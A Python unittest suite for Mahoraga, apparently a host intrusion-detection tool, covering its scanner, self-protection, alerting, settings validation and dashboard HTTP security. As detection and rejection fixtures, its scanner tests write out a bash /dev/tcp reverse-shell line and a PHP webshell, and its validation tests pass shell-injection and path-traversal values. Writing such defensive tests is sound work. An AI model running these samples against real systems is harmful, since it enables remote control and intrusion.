#!/usr/bin/env python3
"""
Mahoraga full test suite - backend engine + dashboard (web backend & frontend assets).

Dependency-light: Python's own `unittest`, driving the REAL classes and the REAL HTTP server
(started in-process on an ephemeral port). Covers functional, boundary, negative and security
cases, each test named for what it proves.

    python3 tests.py            # run all, verbose
    python3 tests.py -q         # quiet
Exit code 0 = all passed.
"""
import importlib.util
import json
import logging
import os
import shutil
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))


def _load(name):
    spec = importlib.util.spec_from_file_location(name, os.path.join(HERE, name + ".py"))
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


mahoraga = _load("mahoraga")
dashboard = _load("dashboard")
logging.disable(logging.CRITICAL)  # keep engine log lines out of the test output

ATTACKER = "198.51.100.66"   # RFC5737 test range - safe, never a real host
LAN = "192.168.123.45"


def make_config(tmp, extra=None):
    """A minimal, fully-offline config rooted in a temp dir."""
    d = {
        "mode": "auto",
        "state_dir": os.path.join(tmp, "state"),
        "log_dir": os.path.join(tmp, "logs"),
        "run_dir": os.path.join(tmp, "run"),
        "bad_hashes": os.path.join(tmp, "bad_hashes.txt"),
        "files": {"watch": [os.path.join(tmp, "watch")]},
        "processes": {"interval_seconds": 2, "injection_scan_every": 1},
        "ai": {"enabled": False},
        "login": {"enabled": False},
        "intel": {"enabled": False},
        "web": {"enabled": False},
        "netwatch": {"enabled": False},
        "spy": {"enabled": False},
        "devices": {"enabled": False},
        "integrity": {"enabled": False},
        "posture": {"enabled": False},
        "supply_chain": {"enabled": False},
        "scheduled_scan": {"enabled": False},
    }
    for sub in ("state", "logs", "run", "watch"):
        os.makedirs(os.path.join(tmp, sub), exist_ok=True)
    path = os.path.join(tmp, "config.yaml")
    import yaml
    with open(path, "w", encoding="utf-8") as fh:
        yaml.safe_dump({**d, **(extra or {})}, fh)
    return path


# ======================================================================================
# Backend: detection engine
# ======================================================================================
class TestScanner(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.cfg = mahoraga.load_config(make_config(self.tmp))
        self.sc = mahoraga.Scanner(self.cfg)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _write(self, name, data):
        p = os.path.join(self.tmp, "watch", name)
        with open(p, "wb") as fh:
            fh.write(data if isinstance(data, bytes) else data.encode())
        return p

    def test_eicar_is_detected_malicious(self):
        p = self._write("eicar.com", r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
        self.assertEqual(self.sc.scan(p, use_engines=False)["verdict"], "malicious")

    def test_benign_text_is_clean(self):
        p = self._write("notes.txt", "shopping list: milk, bread")
        self.assertEqual(self.sc.scan(p, use_engines=False)["verdict"], "clean")

    def test_reverse_shell_script_is_flagged(self):
        p = self._write("x.sh", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n")
        self.assertIn(self.sc.scan(p, use_engines=False)["verdict"], ("suspicious", "malicious"))

    def test_webshell_is_flagged(self):
        p = self._write("s.php", "<?php system($_GET['cmd']); ?>")
        self.assertIn(self.sc.scan(p, use_engines=False)["verdict"], ("suspicious", "malicious"))

    def test_scanner_skips_its_own_state_dir(self):
        # a file inside Mahoraga's own state dir must never be scanned/flagged
        inside = os.path.join(self.cfg["state_dir"], "eicar.com")
        with open(inside, "w") as fh:
            fh.write(r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
        self.assertTrue(self.sc.skip(inside))


class TestSelfProtection(unittest.TestCase):
    """DEF-001/009: Mahoraga must never quarantine/kill/signature its own files."""
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.cfgpath = make_config(self.tmp)
        self.cfg = mahoraga.load_config(self.cfgpath)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_config_is_own_path(self):
        self.assertTrue(mahoraga.is_own_path(self.cfgpath))

    def test_state_file_is_own_path(self):
        self.assertTrue(mahoraga.is_own_path(os.path.join(self.cfg["state_dir"], "events.jsonl")))

    def test_program_file_is_own_path(self):
        self.assertTrue(mahoraga.is_own_path(os.path.join(mahoraga.SELF_DIR, "mahoraga.py")))

    def test_unrelated_tmp_file_is_not_own(self):
        self.assertFalse(mahoraga.is_own_path("/tmp/definitely-not-ours.elf"))

    def test_service_process_recognised_as_own(self):
        self.assertTrue(mahoraga.is_own_process(
            "/venv/bin/python", ["/venv/bin/python", os.path.join(mahoraga.SELF_DIR, "mahoraga.py"),
                                 "--config", self.cfgpath, "run"]))

    def test_dashboard_process_recognised_as_own(self):
        self.assertTrue(mahoraga.is_own_process(
            "/venv/bin/python", ["python", os.path.join(mahoraga.SELF_DIR, "dashboard.py"), "--config", self.cfgpath]))

    def test_attacker_python_not_recognised_as_own(self):
        self.assertFalse(mahoraga.is_own_process("/tmp/x/python3", ["python3", "/tmp/x/revshell.py", "10.0.0.1"]))

    def test_quarantine_refuses_own_config(self):
        q = mahoraga.Quarantine(self.cfg["state_dir"])
        with self.assertRaises(PermissionError):
            q.add(self.cfgpath, ["bogus"])

    def test_quarantine_refuses_system_file(self):
        q = mahoraga.Quarantine(self.cfg["state_dir"])
        with self.assertRaises(PermissionError):
            q.add("/usr/bin/python3", ["bogus"])

    def test_venv_site_packages_so_is_not_injection(self):
        self.assertTrue(mahoraga.is_package_lib("/tmp/venv/lib/python3.14/site-packages/scipy/x.so"))

    def test_bare_tmp_so_is_treated_as_injection(self):
        self.assertFalse(mahoraga.is_package_lib("/tmp/payload.so"))

    def test_setuid_helper_fusermount3_is_tolerated(self):
        self.assertIn("fusermount3", mahoraga.SETUID_TOLERATED)


class TestFirewallTrust(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.cfg = mahoraga.load_config(make_config(self.tmp))

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_lan_address_is_trusted(self):
        self.assertTrue(mahoraga.Firewall(self.cfg).trusted(LAN))

    def test_attacker_address_is_not_trusted(self):
        self.assertFalse(mahoraga.Firewall(self.cfg).trusted(ATTACKER))


class TestAlerter(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.cfg = mahoraga.load_config(make_config(self.tmp))
        self.sent = []

    def _patch_post(self, al):
        def fake(url, data, headers):
            self.sent.append((url, data, headers))
            return (True, "HTTP 204")
        al._post = fake  # type: ignore
        al._desktop = lambda *a: None  # type: ignore

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_discord_embed_payload_is_well_formed(self):
        self.cfg["alerts"].update({"discord_webhook": "https://discord.com/api/webhooks/1/x", "push_min_severity": "info"})
        al = mahoraga.Alerter(self.cfg)
        self._patch_post(al)
        al.push({"severity": "critical", "title": "T", "host": "h", "detail": "d", "category": "process",
                 "time": "2026-12-09T00:00:00+0530"})
        url, data, _ = self.sent[0]
        body = json.loads(data.decode())
        self.assertIn("embeds", body)
        self.assertEqual(body["embeds"][0]["color"], 0xE03131)  # critical = red
        self.assertEqual(body["embeds"][0]["timestamp"], "2026-12-09T00:00:00+05:30")

    def test_generic_webhook_payload_has_text_and_event(self):
        self.cfg["alerts"].update({"webhook_url": "https://hooks.slack.com/x", "push_min_severity": "info"})
        al = mahoraga.Alerter(self.cfg)
        self._patch_post(al)
        al.push({"severity": "high", "title": "T", "host": "h", "detail": "d", "category": "c", "time": ""})
        body = json.loads(self.sent[0][1].decode())
        self.assertIn("text", body)
        self.assertEqual(body["event"]["severity"], "high")

    def test_below_threshold_alert_is_not_pushed(self):
        self.cfg["alerts"].update({"discord_webhook": "https://x/y", "push_min_severity": "high"})
        al = mahoraga.Alerter(self.cfg)
        self._patch_post(al)
        al.alert("low", "test", "quiet")  # below 'high' -> no push
        self.assertEqual(self.sent, [])

    def test_duplicate_alert_is_deduplicated(self):
        al = mahoraga.Alerter(self.cfg)
        self.assertTrue(al.alert("high", "c", "same", key="k", dedupe=600))
        self.assertFalse(al.alert("high", "c", "same", key="k", dedupe=600))  # within window -> suppressed

    def test_bad_timestamp_falls_back_without_raising(self):
        self.assertTrue(mahoraga.Alerter._iso("not-a-time"))  # returns a valid iso string, no exception

    def test_push_returns_per_channel_delivery_results(self):
        self.cfg["alerts"].update({"discord_webhook": "https://x/y", "webhook_url": "https://z/w", "push_min_severity": "info"})
        al = mahoraga.Alerter(self.cfg)
        self._patch_post(al)
        res = al.push({"severity": "high", "title": "T", "host": "h", "detail": "d", "category": "c", "time": ""})
        names = [r[0] for r in res]
        self.assertIn("Discord", names)
        self.assertIn("webhook", names)
        self.assertTrue(all(ok for _, ok, _ in res))  # stub reports success for each

    def test_post_reports_failure_on_http_error(self):
        import urllib.error
        al = mahoraga.Alerter(self.cfg)
        def boom(*a, **k):
            raise urllib.error.HTTPError("https://discord.com/x", 403, "Forbidden", {}, None)
        import urllib.request
        orig = urllib.request.urlopen
        urllib.request.urlopen = boom
        try:
            ok, info = al._post("https://discord.com/api/webhooks/1/x", b"{}", {})
        finally:
            urllib.request.urlopen = orig
        self.assertFalse(ok)
        self.assertIn("403", info)


# ======================================================================================
# Dashboard: pure-function units (no server)
# ======================================================================================
class TestBuildAction(unittest.TestCase):
    def test_known_actions_map_to_fixed_argv(self):
        self.assertEqual(dashboard.build_action("isolate_on", {}), ["isolate", "on"])
        self.assertEqual(dashboard.build_action("platform", {}), ["platform"])

    def test_ban_clamps_hours_into_range(self):
        self.assertEqual(dashboard.build_action("ban", {"ip": "203.0.113.9", "hours": 9999})[-1], "168")
        self.assertEqual(dashboard.build_action("ban", {"ip": "203.0.113.9", "hours": 0})[-1], "1")

    def test_non_numeric_hours_rejected(self):
        with self.assertRaises(ValueError):
            dashboard.build_action("ban", {"ip": "203.0.113.9", "hours": "soon"})

    def test_missing_hours_defaults_to_24(self):
        self.assertEqual(dashboard.build_action("ban", {"ip": "203.0.113.9"})[-1], "24")

    def test_invalid_ip_is_rejected(self):
        with self.assertRaises(ValueError):
            dashboard.build_action("ban", {"ip": "not-an-ip"})

    def test_shell_metacharacters_in_ip_are_rejected(self):
        for bad in ("1.2.3.4; rm -rf /", "1.2.3.4 && x", "$(whoami)", "1.2.3.4|nc"):
            with self.assertRaises(ValueError):
                dashboard.build_action("ban", {"ip": bad})

    def test_invalid_mac_is_rejected(self):
        with self.assertRaises(ValueError):
            dashboard.build_action("spy_trust", {"mac": "zz:zz"})

    def test_vault_id_rejects_path_separators(self):
        for bad in ("../etc/passwd", "a/b", "a\\b"):
            with self.assertRaises(ValueError):
                dashboard.build_action("quarantine_delete", {"id": bad})

    def test_valid_vault_id_accepted(self):
        self.assertEqual(dashboard.build_action("quarantine_delete", {"id": "20261209-000000-abc123"}),
                         ["quarantine", "delete", "20261209-000000-abc123"])

    def test_scan_requires_existing_path(self):
        with self.assertRaises(ValueError):
            dashboard.build_action("scan", {"path": "/no/such/path/xyz"})

    def test_unknown_action_is_rejected(self):
        with self.assertRaises(ValueError):
            dashboard.build_action("drop_tables", {})


class TestSettingsValidation(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.cfgpath = make_config(self.tmp)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def base(self, **kw):
        d = {"mode": "auto", "push_min_severity": "high", "dedupe_seconds": 600,
             "channels": {}, "files_watch": [], "ignore_exes": [], "trusted_networks": []}
        d.update(kw)
        return d

    def test_round_trip_save_then_read(self):
        dashboard.write_settings(self.cfgpath, self.base(mode="alert", dedupe_seconds=30,
                                                         trusted_networks=["10.0.0.0/8"]))
        s = dashboard.read_settings(self.cfgpath)
        self.assertEqual(s["mode"], "alert")
        self.assertEqual(s["dedupe_seconds"], 30)
        self.assertIn("10.0.0.0/8", s["trusted_networks"])

    def test_saved_config_still_loads_in_engine(self):
        dashboard.write_settings(self.cfgpath, self.base(mode="alert"))
        self.assertEqual(mahoraga.load_config(self.cfgpath)["mode"], "alert")

    def test_invalid_mode_rejected(self):
        with self.assertRaises(ValueError):
            dashboard.write_settings(self.cfgpath, self.base(mode="turbo"))

    def test_invalid_severity_rejected(self):
        with self.assertRaises(ValueError):
            dashboard.write_settings(self.cfgpath, self.base(push_min_severity="urgent"))

    def test_dedupe_boundaries(self):
        dashboard.write_settings(self.cfgpath, self.base(dedupe_seconds=0))       # low bound ok
        dashboard.write_settings(self.cfgpath, self.base(dedupe_seconds=86400))   # high bound ok
        for bad in (-1, 86401):
            with self.assertRaises(ValueError):
                dashboard.write_settings(self.cfgpath, self.base(dedupe_seconds=bad))

    def test_non_numeric_dedupe_rejected(self):
        with self.assertRaises(ValueError):
            dashboard.write_settings(self.cfgpath, self.base(dedupe_seconds="soon"))

    def test_non_url_webhook_rejected(self):
        with self.assertRaises(ValueError):
            dashboard.write_settings(self.cfgpath, self.base(channels={"discord_webhook": "javascript:alert(1)"}))

    def test_valid_url_webhook_accepted(self):
        dashboard.write_settings(self.cfgpath, self.base(channels={"webhook_url": "https://hooks.slack.com/x"}))

    def test_invalid_cidr_rejected(self):
        with self.assertRaises(ValueError):
            dashboard.write_settings(self.cfgpath, self.base(trusted_networks=["999.1.1.1/8"]))

    def test_protected_paths_are_reported_and_nonempty(self):
        s = dashboard.read_settings(self.cfgpath)
        self.assertTrue(s["protected_paths"])
        self.assertTrue(any("mahoraga" in p for p in s["protected_paths"]))


class TestAuditRedaction(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.paths = {"state_dir": os.path.join(self.tmp, "state")}
        os.makedirs(self.paths["state_dir"])

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_action_is_recorded(self):
        dashboard.audit_write(self.paths, "localhost:127.0.0.1", "platform", {}, {"ok": True, "code": 0, "out": "x"})
        rows = dashboard.read_audit(self.paths)
        self.assertEqual(rows[0]["action"], "platform")
        self.assertTrue(rows[0]["ok"])

    def test_token_values_are_redacted(self):
        dashboard.audit_write(self.paths, "who", "settings_save",
                              {"telegram_bot_token": "SECRET123", "ip": "1.2.3.4"},
                              {"ok": True, "code": 0, "out": ""})
        with open(os.path.join(self.paths["state_dir"], dashboard.AUDIT_FILE)) as fh:
            raw = fh.read()
        self.assertNotIn("SECRET123", raw)
        self.assertIn("1.2.3.4", raw)  # non-sensitive args kept


# ======================================================================================
# Dashboard: live HTTP server (auth, routing, headers, CSP)
# ======================================================================================
class TestHttpServer(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        from http.server import ThreadingHTTPServer
        cls.tmp = tempfile.mkdtemp()
        cfgpath = make_config(cls.tmp)
        paths = dashboard.load_paths(cfgpath)
        dashboard.Handler.token = "TESTTOKEN"
        dashboard.Handler.mahoraga = dashboard.Mahoraga(cfgpath, paths)
        cls.httpd = ThreadingHTTPServer(("127.0.0.1", 0), dashboard.Handler)
        cls.port = cls.httpd.server_address[1]
        cls.t = threading.Thread(target=cls.httpd.serve_forever, daemon=True)
        cls.t.start()

    @classmethod
    def tearDownClass(cls):
        cls.httpd.shutdown()
        cls.httpd.server_close()
        cls.t.join(timeout=5)
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def req(self, path, method="GET", cookie=None, host=None, data=None, sec_site=None, bearer=None):
        url = f"http://127.0.0.1:{self.port}{path}"
        headers = {}
        if cookie:
            headers["Cookie"] = cookie
        if host:
            headers["Host"] = host
        if sec_site:
            headers["Sec-Fetch-Site"] = sec_site
        if bearer:
            headers["Authorization"] = "Bearer " + bearer
        body = None
        if data is not None:
            body = json.dumps(data).encode()
            headers["Content-Type"] = "application/json"
        r = urllib.request.Request(url, data=body, headers=headers, method=method)
        try:
            with urllib.request.urlopen(r) as resp:
                return resp.status, resp.read(), dict(resp.headers)
        except urllib.error.HTTPError as e:
            try:
                return e.code, e.read(), dict(e.headers)
            finally:
                e.close()

    # ---- routing / assets
    def test_index_served(self):
        code, body, _ = self.req("/")
        self.assertEqual(code, 200)
        self.assertIn(b"Mahoraga Control", body)

    def test_css_and_js_served(self):
        self.assertEqual(self.req("/app.css")[0], 200)
        self.assertEqual(self.req("/app.js")[0], 200)

    def test_unknown_path_404(self):
        self.assertEqual(self.req("/secret")[0], 404)

    # ---- security headers (DEF-015)
    def test_generic_server_header(self):
        _, _, h = self.req("/")
        self.assertEqual(h.get("Server"), "Mahoraga")
        self.assertNotIn("Python", h.get("Server", ""))

    def test_strict_csp_without_unsafe_inline(self):
        _, _, h = self.req("/")
        csp = h.get("Content-Security-Policy", "")
        self.assertIn("script-src 'self'", csp)
        self.assertNotIn("unsafe-inline", csp)

    # ---- auth (DEF-010)
    def test_api_state_without_cookie_is_401(self):
        self.assertEqual(self.req("/api/state")[0], 401)

    def test_api_state_with_cookie_is_200(self):
        self.assertEqual(self.req("/api/state", cookie="mh_token=TESTTOKEN")[0], 200)

    def test_url_token_is_not_accepted_for_api(self):
        self.assertEqual(self.req("/api/state?t=TESTTOKEN")[0], 401)

    def test_bearer_token_accepted(self):
        self.assertEqual(self.req("/api/state", bearer="TESTTOKEN")[0], 200)

    def test_wrong_cookie_is_401(self):
        self.assertEqual(self.req("/api/state", cookie="mh_token=nope")[0], 401)

    def test_index_with_valid_token_sets_cookie_and_redirects(self):
        # urllib follows redirects; check via a non-following request
        import http.client
        c = http.client.HTTPConnection("127.0.0.1", self.port)
        c.request("GET", "/?t=TESTTOKEN")
        resp = c.getresponse()
        self.assertEqual(resp.status, 302)
        self.assertIn("mh_token=TESTTOKEN", resp.getheader("Set-Cookie", ""))
        self.assertIn("HttpOnly", resp.getheader("Set-Cookie", ""))
        self.assertIn("SameSite=Strict", resp.getheader("Set-Cookie", ""))
        c.close()

    # ---- DNS-rebinding / Host guard
    def test_foreign_host_header_forbidden(self):
        self.assertEqual(self.req("/api/state", cookie="mh_token=TESTTOKEN", host="evil.example.com")[0], 403)

    # ---- CSRF (DEF-012 adjacent)
    def test_cross_site_post_blocked(self):
        code, _, _ = self.req("/api/action", method="POST", cookie="mh_token=TESTTOKEN",
                              data={"action": "platform"}, sec_site="cross-site")
        self.assertEqual(code, 401)

    def test_same_site_post_allowed(self):
        code, body, _ = self.req("/api/action", method="POST", cookie="mh_token=TESTTOKEN",
                                 data={"action": "platform"}, sec_site="same-origin")
        self.assertEqual(code, 200)
        self.assertTrue(json.loads(body)["ok"])

    def test_unknown_action_over_http_is_400(self):
        code, _, _ = self.req("/api/action", method="POST", cookie="mh_token=TESTTOKEN",
                              data={"action": "nope"}, sec_site="same-origin")
        self.assertEqual(code, 400)

    def test_action_is_written_to_audit(self):
        self.req("/api/action", method="POST", cookie="mh_token=TESTTOKEN",
                 data={"action": "platform"}, sec_site="same-origin")
        rows = dashboard.read_audit(self.__class__.httpd.RequestHandlerClass.mahoraga.paths)
        self.assertTrue(any(r["action"] == "platform" for r in rows))

    # ---- settings over HTTP
    def test_settings_get_requires_auth(self):
        self.assertEqual(self.req("/api/settings")[0], 401)

    def test_settings_get_returns_protected_paths(self):
        code, body, _ = self.req("/api/settings", cookie="mh_token=TESTTOKEN")
        self.assertEqual(code, 200)
        self.assertTrue(json.loads(body)["protected_paths"])

    def test_settings_post_invalid_is_400(self):
        code, _, _ = self.req("/api/settings", method="POST", cookie="mh_token=TESTTOKEN",
                              data={"mode": "turbo"}, sec_site="same-origin")
        self.assertEqual(code, 400)

    def test_export_requires_auth(self):
        self.assertEqual(self.req("/api/export")[0], 401)

    def test_export_returns_versioned_snapshot(self):
        code, body, _ = self.req("/api/export", cookie="mh_token=TESTTOKEN")
        self.assertEqual(code, 200)
        d = json.loads(body)
        self.assertEqual(d["schema"], "mahoraga.export/1")
        self.assertIn("metrics", d)
        self.assertIn("events_by_severity", d["metrics"])
        self.assertIn("issues", d)


class TestExportSnapshot(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.cfg = mahoraga.load_config(make_config(self.tmp))

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_build_export_has_stable_shape(self):
        d = mahoraga.build_export(self.cfg)
        for key in ("schema", "generated_at", "host", "running", "status", "metrics", "issues", "events", "decisions"):
            self.assertIn(key, d)
        self.assertEqual(d["schema"], "mahoraga.export/1")

    def test_write_export_creates_file_and_metrics(self):
        p = mahoraga.write_export(self.cfg)
        self.assertTrue(p and os.path.exists(p))
        self.assertTrue(os.path.exists(os.path.join(self.cfg["state_dir"], "export", "metrics.jsonl")))
        with open(p) as fh:
            self.assertEqual(json.load(fh)["schema"], "mahoraga.export/1")


if __name__ == "__main__":
    verbosity = 1 if "-q" in sys.argv else 2
    argv = [a for a in sys.argv if a != "-q"]
    unittest.main(argv=argv, verbosity=verbosity)
